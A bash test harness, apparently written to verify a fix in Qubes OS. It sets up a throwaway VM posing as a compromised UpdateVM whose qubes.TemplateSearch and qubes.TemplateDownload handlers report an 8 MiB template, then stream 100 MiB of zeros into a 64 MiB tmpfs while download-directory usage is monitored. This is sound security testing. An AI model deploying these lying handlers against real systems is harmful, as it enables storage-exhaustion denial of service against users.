#!/bin/bash
# EXP-U1b-ver F03 live: a compromised UpdateVM (here: a throwaway qube passed
# with --updatevm) answers qubes.TemplateSearch with dlsize=8 MiB and then
# streams a real ITL-signed template header followed by 100 MiB of zeros.
# Download dir is a 64 MiB tmpfs, so dom0's root filesystem is never at risk.
VM=u1bver-uvm
D=/home/user/u1bver
DL=$D/dl
echo "### host $(hostname) boot_id $(cat /proc/sys/kernel/random/boot_id) date $(date -u +%FT%TZ)"
rpm -q qubes-core-admin-client qubes-rpm-oxide
case "$1" in
setup)
    qvm-create --class AppVM --template debian-13-xfce --label red --prop netvm= "$VM"
    qvm-start "$VM"
    qvm-run -q --pass-io -u root "$VM" 'cat > /run/head.bin; chmod 644 /run/head.bin' < "$D/head4m.bin"
    qvm-run -q --pass-io -u root "$VM" 'cat > /etc/qubes-rpc/qubes.TemplateSearch; chmod 755 /etc/qubes-rpc/qubes.TemplateSearch' <<'EOF'
#!/bin/sh
cat >/dev/null
printf 'qubes-template-debian-13-minimal|0|4.3.0|202607181310|qubes-templates-itl|8388608|1784388124|GPLv3+|https://www.qubes-os.org|Qubes template for debian-13-minimal|test|\n'
EOF
    qvm-run -q --pass-io -u root "$VM" 'cat > /etc/qubes-rpc/qubes.TemplateDownload; chmod 755 /etc/qubes-rpc/qubes.TemplateDownload' <<'EOF'
#!/bin/sh
# real signed header + start of the real payload, then 100 MiB of zeros
cat /run/head.bin
head -c 104857600 /dev/zero
EOF
    qvm-run -q --pass-io -u root "$VM" 'ls -l /etc/qubes-rpc/qubes.Template* /run/head.bin'
    mkdir -p "$DL"
    mount -t tmpfs -o size=64m,uid=1000,gid=1000,mode=0755 u1bver-dl "$DL"
    df -h "$DL"
    ;;
run)
    PP=$2
    [ -n "$PP" ] && envset="PYTHONPATH=$PP" || envset="QVMT_INSTALLED=1"
    echo "download dir: $(df -B1 --output=size,used,avail "$DL" | tail -1)"
    ( peak=0; while [ ! -e "$D/f03.stop" ]; do u=$(df -B1 --output=used "$DL" | tail -1); [ "$u" -gt "$peak" ] && peak=$u && echo "$peak" > "$D/f03.peak"; sleep 0.2; done ) &
    mon=$!
    echo "\$ runuser -u user -- env $envset qvm-template --updatevm $VM download --downloaddir $DL debian-13-minimal"
    start=$(date +%s%N)
    runuser -u user -- env "$envset" qvm-template --updatevm "$VM" download --downloaddir "$DL" debian-13-minimal 2>&1 | tr '\r' '\n' | grep -v '^\s*$' | tail -4
    echo "exit status: ${PIPESTATUS[0]}, took $(( ($(date +%s%N) - start) / 1000000 )) ms"
    sleep 1; touch "$D/f03.stop"; wait $mon; rm -f "$D/f03.stop"
    echo "peak bytes used in download dir while streaming (claimed dlsize 8388608): $(cat "$D/f03.peak")"
    echo "download dir after: $(df -B1 --output=size,used,avail "$DL" | tail -1), files: $(find "$DL" -type f | wc -l)"
    rm -f "$D/f03.peak"
    ;;
cleanup)
    umount "$DL" && rmdir "$DL"
    qvm-shutdown --wait "$VM"
    qvm-remove -f "$VM"
    qvm-check -q "$VM" 2>/dev/null && echo "WARNING $VM still present" || echo "$VM removed"
    ;;
esac
